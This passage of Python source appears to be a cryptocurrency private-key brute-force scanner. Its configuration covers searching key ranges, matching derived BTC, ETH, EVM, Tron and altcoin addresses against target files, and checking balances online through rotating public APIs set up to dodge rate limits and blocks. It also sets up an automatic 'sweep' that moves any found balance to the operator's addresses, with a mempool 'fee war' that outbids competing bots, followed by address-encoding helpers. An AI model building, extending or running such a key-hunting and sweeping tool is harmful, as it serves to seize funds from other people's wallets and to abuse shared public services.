BTC_EXTRA_DELAY = 0.5                # extra seconds added on top of ONLINE_INTERVAL before
                                     # EACH of the 4 BTC slots (uncompressed/compressed/bech32/
                                     # nested), so BTC is checked a bit less often than the others
# BTC online check order: uncompressed first, compressed 3 coins later, bech32 (bc1) and
# nested (3...) after the 6th coin (LTC) - see ONLINE_SCHEDULE. One slot is checked every
# ONLINE_INTERVAL seconds (+ BTC_EXTRA_DELAY for the 4 BTC slots).
ONLINE_SCHEDULE = ["BTC_UNCOMPRESSED", "ETH", "BCH", "DASH",
                   "BTC_COMPRESSED", "DOGE", "LTC", "LTC_BECH32",
                   "BTC_BECH32", "BTC_NESTED", "TRX", "BNB", "MATIC", "AVAX", "FTM", "ARB", "OP"]
# BTC online balance check chain (failover order, all key-free):
#   healthy:  blockstream.info <-> mempool.space (esplora) in ALTERNATION, so each host
#             receives at most ~1 request/second (anti-block; no API key needed anywhere)
#   backup 1: Guarda's Blockbook (btcbook.guarda.co - no API key; balance returned as a
#             STRING in BTC units like "1.5", converted by _btc_balance_sat with float*1e8)
#   backup 2: trezor's Blockbook (btc1.trezor.io - same Blockbook JSON format as Guarda)
# BTC 3... (nested segwit) IS checked online as well: every BTC format is checked BOTH
# online and offline (the old "3... offline only" rule was removed by request).
GUARDA_BTC_API = "https://btcbook.guarda.co/api/v1/address/"
# esplora API (same format for both): covers every BTC address type, legacy/P2SH/bech32 alike.
ESPLORA_BASES = ["https://blockstream.info/api/", "https://mempool.space/api/"]
TREZOR_BTC_API = "https://btc1.trezor.io/api/v2/address/"
API_URL = GUARDA_BTC_API                        # default base for fetch_address(); the live
                                                # check rotates through BTC_APIS (below)
API_URL_BACKUP = ESPLORA_BASES[0] + "address/"  # kept for compatibility
ONLINE_TIMEOUT = 12

ETH_ENABLED = True                  # also scan Ethereum addresses
ETH_ADDRESS_FILE = "adress1.txt"    # Ethereum target addresses (0x...), optional file
ETH_RPC_URL = "https://ethereum-rpc.publicnode.com"   # public JSON-RPC used for eth_getBalance
# ETH RPC backups (live-tested): if the primary is blocked/rate limited, the check rotates
# through these automatically (ONLINE_STATE["eth"]["api_idx"], see _service_fail).
ETH_RPC_URL_BACKUPS = [
    "https://eth.drpc.org",
    "https://gateway.tenderly.co/public/mainnet",
    "https://rpc.flashbots.net",
]
CHECK_BTC_UNCOMPRESSED = True       # False = skip the uncompressed hash (BTC, BCH, Dash, DOGE, LTC; faster)

# EVM-compatible chains: ONLINE BALANCE CHECK ONLY, by request - no offline target-address
# matching, no sweep. Every EVM chain uses the exact same address derivation as ETH (same
# secp256k1 pubkey -> keccak -> last 20 bytes), so none of them need a target file or any
# extra per-key work in the offline scan (scan_page already computes that hash for ETH) -
# each just gets its own random-sample slot in the online check, on its OWN public RPC (a
# different provider/node per chain, so none of them share a quota with each other or ETH),
# which costs nothing in scan speed. name -> (public RPC URL, native coin symbol for display).
EVM_EXTRA_ENABLED = True
# name -> (public RPC URL, native coin symbol for display, EIP-155 chain ID for signing)
# Every primary below was live-tested. If a primary is ever blocked/rate limited, the check
# automatically rotates to its backup list in EVM_BACKUP_RPC (see _service_fail/_api_count).
EVM_EXTRA_CHAINS = {
    "BNB":   ("https://bsc-dataseed.binance.org/",       "BNB",   56),     # BNB Smart Chain
    "MATIC": ("https://polygon-bor-rpc.publicnode.com",  "MATIC", 137),    # Polygon
    "AVAX":  ("https://api.avax.network/ext/bc/C/rpc",   "AVAX",  43114),  # Avalanche C-Chain
    "FTM":   ("https://rpc.fantom.network",              "FTM",   250),    # Fantom
    "ARB":   ("https://arb1.arbitrum.io/rpc",            "ETH",   42161),  # Arbitrum One
    "OP":    ("https://mainnet.optimism.io",             "ETH",   10),     # Optimism
}
# Backup RPC endpoints per chain (all live-tested too). Rotation happens automatically when
# the current endpoint fails/blocked: ONLINE_STATE[chain]["api_idx"] advances and the check
# resumes on the next endpoint after a cooldown instead of hammering a blocked one.
EVM_BACKUP_RPC = {
    "BNB":   ["https://bsc-dataseed1.defibit.io", "https://bsc-dataseed1.ninicoin.io",
              "https://bsc-rpc.publicnode.com"],
    "MATIC": ["https://polygon-rpc.com"],
    "AVAX":  ["https://avalanche-c-chain-rpc.publicnode.com"],
    "FTM":   ["https://rpcapi.fantom.network"],
    "ARB":   ["https://arbitrum-one-rpc.publicnode.com"],
    "OP":    ["https://optimism-rpc.publicnode.com"],
}
# If an EVM_EXTRA_CHAINS coin has no destination of its own in SWEEP_ADDRESSES, its balance is
# sent to SWEEP_ADDRESSES["ETH"] instead - same address format (0x...), same private key works
# on every EVM chain, so your ETH wallet address is a valid receiving address on all of them.

EXTRA_COINS_ENABLED = True          # also scan BCH, Dash, Dogecoin, Litecoin and Tron
# Base58 P2PKH coins: (name, target file, address version byte, P2SH version bytes to skip)
P2PKH_COINS = [
    ("BTC",  "adress.txt",  0x00, {0x05}),
    ("BCH",  "adress2.txt", 0x00, {0x05}),
    ("DASH", "adress3.txt", 0x4C, {0x10}),
    ("DOGE", "adress4.txt", 0x1E, {0x16}),
    ("LTC",  "adress6.txt", 0x30, {0x32, 0x05}),
]
TRX_ADDRESS_FILE = "adress7.txt"

# Litecoin's 3 address types are all read from the SAME file, adress6.txt, mixed freely:
#   legacy      L...   (P2PKH,        matched like any other P2PKH_COINS entry above)
#   nested-segwit M... (P2SH-segwit,  separate hash -> its own "p3" domain below)
#   native segwit ltc1...(bech32,     same hash as the compressed P2PKH pubkey, so it
#                                     is folded into the normal LTC P2PKH matching)
LTC_ADDRESS_FILE = "adress6.txt"
LTC_SEGWIT_HRP = "ltc"

ONLINE_NEW_COINS = True             # online check also for BCH, Dash, DOGE, LTC and Tron (USDT only)
# Blockbook API v2 base URLs (same JSON format as the BTC one). Change a URL if it stops working.
BLOCKBOOK_URLS = {
    "BCH":  "https://bch1.trezor.io/api/v2/address/",
    "DASH": "https://dash1.trezor.io/api/v2/address/",
    "DOGE": "https://doge1.trezor.io/api/v2/address/",
    "LTC":  "https://ltc1.trezor.io/api/v2/address/",
}


def _bc_token_qs(first: bool = True) -> str:
    """'?token=...' / '&token=...' if BLOCKCYPHER_TOKEN is set, else '' (used by the BlockCypher
    SWEEP helpers further down - BlockCypher is no longer used for the online balance check)."""
    if not BLOCKCYPHER_TOKEN:
        return ""
    return ("?" if first else "&") + "token=" + BLOCKCYPHER_TOKEN


# BCH/DASH/DOGE/LTC each used to share ONE provider (first trezor alone, then BlockCypher
# alone) for the online balance check: one provider blocked = all 4 broken at once, and
# BlockCypher's free tier (100 req/hour, SHARED across every coin on it) couldn't keep up with
# even one of them being polled every ~10s, let alone three. Each coin now has its own,
# different provider, so a block on one never affects the others and none of them share a
# quota. Blockbook (trezor) is kept as each coin's own second-choice fallback, same as before.
def _fetch_blockchair_bch(addr: str) -> dict:
    """Blockchair (bitcoin-cash slug). The generic factory below builds the same fetcher for
    the other coins too (DASH/DOGE/LTC use it as their LAST-RESORT third backend)."""
    return _make_blockchair_fetcher("bitcoin-cash")(addr)


def _make_blockchair_fetcher(slug: str):
    """Blockchair dashboard balance fetcher for one chain slug. Blockchair signals being rate
    limited/blocked with HTTP 200 and {"data": null, "context": {"code": 430, "error":
    "..."}} - NOT an HTTP error status, so it must be checked explicitly or a blocked IP
    silently looks like "balance 0, no history" forever and _service_fail() never triggers."""
    def f(addr: str) -> dict:
        url_addr = addr.split(":", 1)[-1] if ":" in addr else addr   # strip "bitcoincash:"
        data = fetch_address(url_addr,
                             f"https://api.blockchair.com/{slug}/dashboards/address/")
        ctx = data.get("context") or {}
        if data.get("data") is None and ("error" in ctx or ctx.get("code") not in (200, None)):
            raise RuntimeError(f"Blockchair: {ctx.get('error') or ctx.get('code')}")
        try:
            entry = next(iter((data.get("data") or {}).values()))
            a = entry.get("address") or {}
        except StopIteration:
            a = {}
        return {"balance": a.get("balance", 0), "txs": a.get("transaction_count", 0),
                "totalReceived": a.get("received", 0)}
    return f


def _fetch_dash_insight(addr: str) -> dict:
    url = "https://insight.dash.org/insight-api/addr/" + addr + "/balance"
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        sat = int(resp.read().decode("utf-8").strip())        # plain integer, already duffs
    return {"balance": sat, "txs": 0, "totalReceived": 0}


def _fetch_dogechain(addr: str) -> dict:
    url = "https://dogechain.info/api/v1/address/balance/" + addr
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0",
                                               "Accept": "application/json"})
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    # Same class of problem as Blockchair (see _fetch_blockchair_bch): an error here also
    # comes back as HTTP 200 with {"success": 0, "error": "..."} instead of an HTTP error
    # status, so it must be checked explicitly or a block/rate-limit silently looks like a
    # real "balance 0" result forever.
    if data.get("success") != 1:
        raise RuntimeError(f"dogechain.info: {data.get('error') or data}")
    sat = int(round(float(data.get("balance", 0) or 0) * 1e8))   # DOGE (decimal) -> smallest unit
    return {"balance": sat, "txs": 0, "totalReceived": 0}


def _fetch_esplora_ltc(addr: str) -> dict:
    """litecoinspace.org: a community-run esplora instance for Litecoin (same software/API
    shape as blockstream.info/mempool.space, just for LTC) - independent of SoChain, which
    kept having problems. Reuses the same balance math already used for BTC."""
    data = fetch_address(addr, "https://litecoinspace.org/api/address/")
    sat = _esplora_balance_sat(data)
    return {"balance": sat, "txs": 0, "totalReceived": 0}


def _blockbook_fetcher(name: str):
    def f(addr: str) -> dict:
        return fetch_address(addr, BLOCKBOOK_URLS[name])      # already in the shape we need
    return f


OTHER_COIN_FETCHERS = {
    # Each coin: its own independent primary (verified live), then the trezor Blockbook, then
    # Blockchair as a last-resort third backend. One provider being blocked never touches the
    # others, and _service_fail() rotates to the NEXT fetcher on 403/429 or repeated errors.
    "BCH":  [_fetch_blockchair_bch, _blockbook_fetcher("BCH")],
    "DASH": [_fetch_dash_insight,   _blockbook_fetcher("DASH"),
             _make_blockchair_fetcher("dash")],
    "DOGE": [_fetch_dogechain,      _blockbook_fetcher("DOGE"),
             _make_blockchair_fetcher("dogecoin")],
    "LTC":  [_fetch_esplora_ltc,    _blockbook_fetcher("LTC"),
             _make_blockchair_fetcher("litecoin")],
}
TRON_API_URL = "https://api.trongrid.io/v1/accounts/"
# Second free TRON REST API (no key needed): the TronScan backend
# (https://apilist.tronscanapi.com/api/account?address=X -> balance + trc20token_balances).
# If TronGrid blocks or rate-limits this IP, _service_fail() rotates to it automatically
# and rotates back to TronGrid after the service has been healthy again for a while.
TRON_BACKUP_APIS = ["https://apilist.tronscanapi.com/api/account?address="]
TRON_USDT_CONTRACT = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"   # USDT (Tether) on Tron
TRON_API_BASE = "https://api.trongrid.io"
TRON_NATIVE_FEE_BUFFER = 1_100_000  # sun (~1.1 TRX) kept unspent as a bandwidth/fee buffer

# ---- Sweep: stop the scan and move the funds out as soon as a real balance is found ----
SWEEP_ENABLED = True                 # master switch for everything below
SWEEP_ADDRESSES = {                  # <-- PUT YOUR OWN ADDRESSES HERE before relying on this
    "BTC": "", "ETH": "", "BCH": "", "DASH": "", "DOGE": "", "LTC": "",
    "TRX": "",                       # also used for the USDT (TRC20) sweep
    # BNB/MATIC/AVAX/FTM/ARB/OP are optional - leave them out (or empty) and SWEEP_ADDRESSES
    # ["ETH"] is used instead, since the same 0x... address works on every EVM chain.
}
SWEEP_POLL_SECONDS = 15              # how often to check whether the sweep confirmed, AFTER
                                     # the fast window below
SWEEP_FAST_POLL_SECONDS = 3          # how often to check for the first SWEEP_FAST_POLL_WINDOW
                                     # seconds right after broadcasting - this is the window
                                     # where a bot front-running the transaction would show up
                                     # fastest, so it's checked much more often than later on
SWEEP_FAST_POLL_WINDOW = 21          # seconds (should be a multiple of SWEEP_FAST_POLL_SECONDS)
SWEEP_BUMP_AFTER = 45                # seconds unconfirmed before the fee/gas price is raised
SWEEP_BUMP_FACTOR = 1.8              # fee/gas multiplier on every bump
SWEEP_MAX_BUMPS = 12                 # give up bumping after this many tries
SWEEP_CONFIRMATIONS = 1              # confirmations required (UTXO coins) before resuming
UTXO_FEE_RATE = 20                   # starting fee rate (satoshi-like units per vbyte)
ETH_GAS_LIMIT = 21_000
ETH_CHAIN_ID = 1                     # 1 = Ethereum mainnet
TRON_FEE_LIMIT = 30_000_000          # max TRX burned (in sun) for the USDT transfer call
# BTC balance checks use the esplora API (API_URL: blockstream.info); sweeping needs a
# UTXO-capable Blockbook API instead (esplora's broadcast format is different), so BTC keeps
# its own Blockbook base here, separate from API_URL.
UTXO_BROADCAST_URLS = dict(BLOCKBOOK_URLS)
UTXO_BROADCAST_URLS["BTC"] = "https://btc1.trezor.io/api/v2/address/"
# ---- BTC puzzle protection: private submission through MARA Slipstream ----
# When a BTC key is found by a FULL MATCH against your target file (adress.txt - the puzzle
# addresses), the sweep transaction is sent ONLY to MARA Slipstream (slipstream.mara.com),
# never to the public mempool. Reason: spending reveals the public key, and puzzle keys are
# small, so bots can recover the private key from a public broadcast within seconds and
# replace the transaction. Through Slipstream the transaction stays private until MARA mines
# a block with it. Expect to WAIT (often hours) - a higher fee does not make it faster.
# If Slipstream can't be reached, the program does NOT fall back to a public broadcast; the
# signed transaction is saved to SLIPSTREAM_TX_FILE so you can submit it by hand on the site.
BTC_PRIVATE_SUBMIT = False          # False = broadcast publicly to global network immediately (recommended for puzzle 71)
SLIPSTREAM_API = "https://slipstream.mara.com/api/"
SLIPSTREAM_FEE_MARGIN = 2.0          # fee = this x the higher of (Slipstream's required rate,
                                     # live next-block rate), so a fee spike doesn't strand it
SLIPSTREAM_MIN_RATE = 2.0            # used only if Slipstream's /rates can't be read
SLIPSTREAM_POLL_SECONDS = 60         # how often to check whether MARA has mined it
SLIPSTREAM_REPRICE_SECONDS = 1800    # every 30 min: if Slipstream now requires a higher rate
                                     # than ours, replace it (RBF) PRIVATELY with a higher fee
SLIPSTREAM_SUBMIT_RETRIES = 5        # tries per submission before giving up (never public)
SLIPSTREAM_MAX_WAIT_HOURS = 72       # stop waiting after this (the tx stays with MARA)
SLIPSTREAM_TX_FILE = "slipstream_tx.txt"   # every signed tx is saved here BEFORE submission
# ---- BTC mempool watch + fee war (RBF) ----
# While our sweep waits (Slipstream or public), the PUBLIC mempool is watched for any OTHER
# transaction spending the same coins. A spender counts as an ENEMY only if it is not one of our
# own txids AND at least one of its outputs pays an address that is NOT our SWEEP_ADDRESSES["BTC"]
# (so our own tx - e.g. once MARA relays it - is never fought). On an enemy, a replacement
# (RBF) with a higher fee rate AND a higher absolute fee (BIP125 rules 3+4) is built and
# broadcast PUBLICLY (the key is already exposed at that point) and to Slipstream, again and
# again every time the bot re-bids, until one side confirms.
BTC_MEMPOOL_WAR = True
BTC_FEE_PREMIUM = 2.0                # BTC public sweep: start at 3x the live next-block rate and
                                     # do NOT keep raising it - just wait (see BTC_PATIENT_HOURS)
BTC_PATIENT_HOURS = 72               # BTC: how long to calmly wait for a confirmation while
                                     # watching the mempool; the fee is only raised when a
                                     # FOREIGN tx shows up (fee war) or ours is dropped
BTC_CONFIRM_CHECK_SECONDS = 60       # BTC: how often to ask "is it confirmed yet?" while waiting
WAR_WATCH_SECONDS = 2                # how often the public mempool is checked
WAR_OUTBID_FACTOR = 1.30             # our new rate = at least enemy rate x this ...
WAR_MIN_EXTRA_RATE = 3.0             # ... and at least enemy rate + this many sat/vB
WAR_INCREMENTAL_RATE = 1.0           # BIP125 rule 4: new fee >= old fee + our vsize x this
WAR_MAX_FEE_FRACTION = 0.95          # in a war, up to this share of the balance may go to fees
                                     # (better to the miner than to the bot)
WAR_MAX_ROUNDS = 80                  # stop re-bidding after this many replacements
WAR_RETRY_SAME_SECONDS = 12          # enemy tx still there after this long -> bid again higher
WAR_MAX_MINUTES = 180                # give up watching the war after this long
# BTC_PRIVATE_MAX_BITS was the old bit-length-based routing rule (any key this small went
# through Slipstream). By request, BTC routing is now purely file-based instead - see
# IN_RANDOM_SEARCH, defined near SCAN_PAUSED further down: range.txt finds always use
# Slipstream, range1.txt finds always use the normal public sweep, regardless of key size.
SHOW_ONLINE_ERRORS = False          # print network/API errors of the online check
ONLINE_DISABLE_AFTER = 5             # (rotation now happens after 2 consecutive errors or
                                     # instantly on 403/429/430; see _service_fail)
ONLINE_COOLDOWN_SECONDS = 120        # auto re-enable a switched-off coin after this long (BTC
                                     # rotates to its backup API instead; see _service_fail)
# BCH/DASH/DOGE/LTC each now have their own, independent provider (see OTHER_COIN_FETCHERS),
# so they no longer share one quota the way they did when all 3 went through BlockCypher.
# This floor just keeps things polite to those free public services - raise/lower per taste.
EXTRA_COIN_MIN_GAP = 8.0
BLOCKCYPHER_TOKEN = ""              # optional free token from blockcypher.com, used only for
                                     # the sweep (see SWEEP_BLOCKCYPHER_BASES further down)
SHOW_ONLINE_CHECKED = True          # print every online-checked address with its balance (nothing saved if 0)
SHOW_ONLINE_STATS = False           # print the "Online check so far" line after each range

RANGE_FILE = "range.txt"
RANGE_FILE_2 = "range1.txt"         # optional: random, unlimited search after range.txt is finished
STATE_FILE = "state.json"
FOUND_FILE = "found.txt"
PREFIX_FILE = "prefix_matches.txt"
ONLINE_FILE = "online_hits.txt"

SHOW_MODE = "none"
# ------------------------------------------------------------

STATE_VERSION = 5
B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
SECP256K1_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141


# ---------- Address helpers ----------
def b58_to_int(s: str) -> int:
    n = 0
    for ch in s:
        idx = B58.find(ch)
        if idx == -1:
            raise ValueError(f"Invalid Base58 character: '{ch}'")
        n = n * 58 + idx
    return n


def wif_to_privkey(wif_str: str) -> tuple:
    """Decodes a WIF private key string -> (secret_int, is_compressed). Raises ValueError."""
    raw = _b58_to_bytes(wif_str.strip())
    if len(raw) < 5 or sha256d(raw[:-4])[:4] != raw[-4:]:
        raise ValueError("bad WIF checksum")
    payload = raw[1:-4]
    if len(payload) == 33 and payload[-1] == 0x01:
        return int.from_bytes(payload[:-1], "big"), True
    elif len(payload) == 32:
        return int.from_bytes(payload, "big"), False
    raise ValueError(f"Invalid WIF payload length ({len(payload)} bytes)")


def hash160(data: bytes) -> bytes:
    return RIPEMD160.new(hashlib.sha256(data).digest()).digest()


def h160_to_addr(h: bytes) -> str:
    payload = b"\x00" + h
    raw = payload + hashlib.sha256(hashlib.sha256(payload).digest()).digest()[:4]
    n = int.from_bytes(raw, "big")
    out = ""
    while n:
        n, r = divmod(n, 58)
        out = B58[r] + out
    pad = len(raw) - len(raw.lstrip(b"\x00"))
    return "1" * pad + out


def privkey_to_wif(k: int, compressed: bool = True) -> str:
    """Converts private key integer to Base58Check Wallet Import Format (WIF)."""
    kb = k.to_bytes(32, "big")
    if compressed:
        return b58check_encode(0x80, kb + b"\x01")
    return b58check_encode(0x80, kb)


def key_addresses(k: int):
    """Compressed and uncompressed address of a private key"""
    pub = PublicKey.from_secret(k.to_bytes(32, "big"))
    return (h160_to_addr(hash160(pub.format(compressed=True))),
            h160_to_addr(hash160(pub.format(compressed=False))))


def eth_hash(pub_uncompressed: bytes) -> bytes:
    """20-byte Ethereum address from a 65-byte uncompressed public key"""
    return keccak.new(digest_bits=256, data=pub_uncompressed[1:]).digest()[-20:]


def to_checksum_address(address: str) -> str:
    """Converts an EVM address to standard EIP-55 checksum format."""
    addr = address.strip()
    if addr.startswith(("0x", "0X")):
        addr = addr[2:]
    if len(addr) != 40 or not all(c in "0123456789abcdefABCDEF" for c in addr):
        raise ValueError(f"Invalid EVM address format: '{address}'")
    addr_lower = addr.lower()
    h = _pure_keccak256(addr_lower.encode("ascii")).hex()
    checksummed = ["0x"]
    for i, ch in enumerate(addr_lower):
        if ch in "0123456789":
            checksummed.append(ch)
        else:
            checksummed.append(ch.upper() if int(h[i], 16) >= 8 else ch)
    return "".join(checksummed)


def validate_eth_address(address: str) -> bool:
    """Validates EVM address: length 40 hex chars, and validates EIP-55 checksum if mixed case."""
    try:
        if not address or not isinstance(address, str):
            return False
        addr = address.strip()
        if not addr.startswith(("0x", "0X")):
            return False
        clean = addr[2:]
        if len(clean) != 40 or not all(c in "0123456789abcdefABCDEF" for c in clean):
            return False
        if not (clean.islower() or clean.isupper()):
            return to_checksum_address(clean) == addr
        return True
    except Exception:
        return False


def key_eth_address(k: int, checksum: bool = True) -> str:
    pub = PublicKey.from_secret(k.to_bytes(32, "big"))
    raw_hex = eth_hash(pub.format(compressed=False)).hex()
    if checksum:
        return to_checksum_address(raw_hex)
    return "0x" + raw_hex


def sha256d(data: bytes) -> bytes:
    return hashlib.sha256(hashlib.sha256(data).digest()).digest()


def _b58_to_bytes(s: str) -> bytes:
    n = b58_to_int(s)
    raw = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return b"\x00" * (len(s) - len(s.lstrip("1"))) + raw


def b58_encode_bytes(raw: bytes) -> str:
    n = int.from_bytes(raw, "big")
    out = ""
    while n:
        n, r = divmod(n, 58)
        out = B58[r] + out
    return "1" * (len(raw) - len(raw.lstrip(b"\x00"))) + out


def b58check_encode(version: int, payload: bytes) -> str:
    raw = bytes([version]) + payload
    return b58_encode_bytes(raw + sha256d(raw)[:4])


def b58check_decode(addr: str):
    """-> (version byte, 20-byte hash160 payload); raises ValueError on a bad checksum OR a
    payload that isn't exactly 20 bytes. Every P2PKH/P2SH address this program ever decodes
    is hash160-based, so this length is always exactly 20 - a shorter or longer payload
    (still checksum-valid, just the wrong length) used to pass through uncaught and could
    produce a malformed, wrong-length push in a scriptSig/scriptPubKey later on."""
    raw = _b58_to_bytes(addr)
    if len(raw) < 5 or sha256d(raw[:-4])[:4] != raw[-4:]:
        raise ValueError("bad checksum")
    payload = raw[1:-4]
    if len(payload) != 20:
        raise ValueError(f"address payload is {len(payload)} bytes, expected 20")
    return raw[0], payload


_CASHADDR_CHARSET = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"


def _cashaddr_polymod(values) -> int:
    c = 1
    for d in values:
        c0 = c >> 35
        c = ((c & 0x07FFFFFFFF) << 5) ^ d
        if c0 & 0x01: c ^= 0x98F2BC8E61
        if c0 & 0x02: c ^= 0x79B76D99E2
        if c0 & 0x04: c ^= 0xF33E5FB3C4
        if c0 & 0x08: c ^= 0xAE2EABE2A8
        if c0 & 0x10: c ^= 0x1E4F43E470
    return c ^ 1


def cashaddr_decode(addr: str):
    """Bitcoin Cash CashAddr -> (type, hash); type 0 = P2PKH, 1 = P2SH"""
    addr = addr.lower()
    prefix, sep, payload = addr.partition(":")
    if not sep:
        prefix, payload = "bitcoincash", addr
    data = [_CASHADDR_CHARSET.index(ch) for ch in payload]
    if _cashaddr_polymod([ord(c) & 0x1F for c in prefix] + [0] + data) != 0:
        raise ValueError("bad checksum")
    acc = bits = 0
    out = bytearray()
    for v in data[:-8]:
        acc = (acc << 5) | v
        bits += 5
        while bits >= 8:
            bits -= 8
            out.append((acc >> bits) & 0xFF)
            acc &= (1 << bits) - 1
    if not out or (out[0] & 7) != 0 or len(out) != 21:
        raise ValueError("unsupported CashAddr size")
    return (out[0] >> 3) & 0x0F, bytes(out[1:])


def cashaddr_encode(h: bytes, prefix: str = "bitcoincash") -> str:
    """20-byte hash160 -> Bitcoin Cash CashAddr (P2PKH)"""
    acc = bits = 0
    five = []
    for byte in bytes([0]) + h:
        acc = (acc << 8) | byte
        bits += 8
        while bits >= 5:
            bits -= 5
            five.append((acc >> bits) & 31)
            acc &= (1 << bits) - 1
    if bits:
        five.append((acc << (5 - bits)) & 31)
    chk = _cashaddr_polymod([ord(c) & 0x1F for c in prefix] + [0] + five + [0] * 8)
    five += [(chk >> 5 * (7 - i)) & 31 for i in range(8)]
    return prefix + ":" + "".join(_CASHADDR_CHARSET[v] for v in five)


# ---------- Fast prefix filter ----------
def prefix_intervals(prefix: str):
    """
    Every hash160 whose address starts with `prefix` falls inside a few numeric intervals.
    The real address is only built (and the prefix re-checked) when a hash160 lands
    inside one of these intervals.
    """
    out = []
    for total_len in range(26, 36):
        pad = total_len - len(prefix)
        if pad < 0:
            continue
        lo = b58_to_int(prefix + "1" * pad) >> 32
        hi = b58_to_int(prefix + "z" * pad) >> 32
        if lo >= (1 << 160):
            continue
        out.append((lo, min(hi, (1 << 160) - 1)))
    return out


def merge_intervals(intervals):
    intervals.sort()
    merged = []
    for lo, hi in intervals:
        if merged and lo <= merged[-1][1] + 1:
            merged[-1] = (merged[-1][0], max(merged[-1][1], hi))
        else:
            merged.append((lo, hi))
    return merged


# ---------- Reading input files ----------
def clean_lines(path: str):
    if not os.path.exists(path):
        sys.exit(f"File not found: {path}")
    with open(path, encoding="utf-8") as f:
        for line in f:
            line = line.split("#", 1)[0].strip()
            if line:
                yield line


REC = 20                             # every target is stored as a 20-byte hash
CACHE_VERSION = 1


def iter_addresses(path: str):
    """Stream the first word of every non-empty, non-comment line (never builds a big list)."""
    with open(path, encoding="utf-8", errors="replace") as f:
        for line in f:
            words = line.split("#", 1)[0].split()
            if words:
                yield words[0]


def bech32_decode_segwit(hrp_expected: str, addr: str):
    """BIP173/BIP350 bech32/bech32m segwit address -> (witver, witness-program bytes). Raises ValueError."""
    a = addr.strip()
    if a.lower() != a and a.upper() != a:
        raise ValueError("mixed case")
    a = a.lower()
    hrp, sep, data_part = a.rpartition("1")
    if not sep or hrp != hrp_expected or len(data_part) < 6:
        raise ValueError("not a bech32 " + hrp_expected + " address")
    try:
        data = [BECH32_CHARSET.index(c) for c in data_part]
    except ValueError:
        raise ValueError("bad bech32 character")
    poly = _bech32_polymod([ord(c) >> 5 for c in hrp] + [0] + [ord(c) & 31 for c in hrp] + data)
    witver = data[0]
    if witver == 0 and poly != 1:
        raise ValueError("bad bech32 checksum for witness v0")
    elif witver > 0 and poly != 0x2bc830a3:
        raise ValueError("bad bech32m checksum for witness v1+ (Taproot)")
    prog = _convertbits(data[1:-6], 5, 8, pad=False)
    if prog is None or not (2 <= len(prog) <= 40) or witver > 16:
        raise ValueError("bad witness program")
    return witver, bytes(prog)


def _btc_p2pkh_decode(addr: str):
    """BTC legacy (1..., version 0x00) and native segwit (bc1..., same hash as compressed
    pubkey) targets, both read from adress.txt - offline matching, zero extra per-key cost
    since it reuses the same compressed-pubkey hash already computed for the legacy check."""
    a = addr.strip()
    if a.lower().startswith("bc1"):
        witver, prog = bech32_decode_segwit("bc", a)
        if witver != 0 or len(prog) != 20:
            raise ValueError("unsupported BTC segwit address")
        return prog
    ver, h = b58check_decode(a)
    if len(h) != 20:
        raise ValueError("bad length")
    if ver == 0x05:
        return None                      # P2SH: not matched offline (no p2sh hash to compare)
    if ver != 0x00:
        raise ValueError("address of another coin")
    return h


def _ltc_p2pkh_decode(addr: str):
    """LTC legacy (L..., version 0x30) and native segwit (ltc1..., same hash as compressed
    pubkey) targets; P2SH-segwit (M..., version 0x32) is handled by _ltc_p2sh_decode instead."""
    a = addr.strip()
    if a.lower().startswith(LTC_SEGWIT_HRP + "1"):
        witver, prog = bech32_decode_segwit(LTC_SEGWIT_HRP, a)
        if witver != 0 or len(prog) != 20:
            raise ValueError("unsupported LTC segwit address")
        return prog
    ver, h = b58check_decode(a)
    if len(h) != 20:
        raise ValueError("bad length")
    if ver == 0x32:
        return None                      # P2SH-segwit: not this decoder's job
    if ver != 0x30:
        raise ValueError("address of another coin")
    return h


def _ltc_p2sh_decode(addr: str):
    """LTC nested-segwit (P2SH, M..., version 0x32) targets only."""
    a = addr.strip()
    if a.lower().startswith(LTC_SEGWIT_HRP + "1"):
        return None                      # native segwit: not this decoder's job
    ver, h = b58check_decode(a)
    if len(h) != 20:
        raise ValueError("bad length")
    if ver != 0x32:
        return None
    return h


def _btc_p2sh_decode(addr: str):
    """BTC nested-segwit (P2SH-P2WPKH, 3..., version 0x05) targets only - the common case of
    a P2SH address backed by a single key (not an arbitrary/multisig redeem script, which
    this scanner has no way to match from one private key alone)."""
    a = addr.strip()
    if a.lower().startswith("bc1"):
        return None                      # native segwit: not this decoder's job
    ver, h = b58check_decode(a)
    if len(h) != 20:
        raise ValueError("bad length")
    if ver != 0x05:
        return None
    return h


def _p2pkh_decoder(name: str, version: int, p2sh_versions):
    def decode(addr: str):
        if name == "BCH" and addr[:1] not in "13":
            typ, h = cashaddr_decode(addr)
            return h if typ == 0 else None              # None = script address, skipped
        ver, h = b58check_decode(addr)
        if len(h) != 20:
            raise ValueError("bad length")
        if ver in p2sh_versions:
            return None
        if ver != version:
            raise ValueError("address of another coin")
        return h
    return decode


def _eth_decode(addr: str) -> bytes:
    a = addr.strip()
    if a.startswith(("0x", "0X")):
        if not validate_eth_address(a):
            # check if valid hex without valid checksum
            clean = a[2:]
            if len(clean) != 40 or not all(c in "0123456789abcdefABCDEF" for c in clean):
                raise ValueError(f"Invalid EVM address '{addr}'")
            # if mixed case but invalid checksum, warn or raise
            if not (clean.islower() or clean.isupper()):
                raise ValueError(f"EIP-55 checksum mismatch for EVM address '{addr}'")
            h = clean
        else:
            h = a[2:]
    else:
        h = a
    raw = bytes.fromhex(h)
    if len(raw) != 20:
        raise ValueError("bad length")
    return raw


def _trx_decode(addr: str) -> bytes:
    ver, h = b58check_decode(addr)
    if ver != 0x41 or len(h) != 20:
        raise ValueError("not a Tron address")
    return h


def _read_records(path: str):
    with open(path, "rb") as f:
        while True:
            block = f.read(REC * 8192)
            if not block:
                return
            for i in range(0, len(block), REC):
                yield block[i:i + REC]


def _merge_unique(runs, out_path: str) -> int:
    n, last = 0, None
    tmp = out_path + ".tmp"
    with open(tmp, "wb") as out:
        buf = bytearray()
        for rec in heapq.merge(*[_read_records(p) for p in runs]):
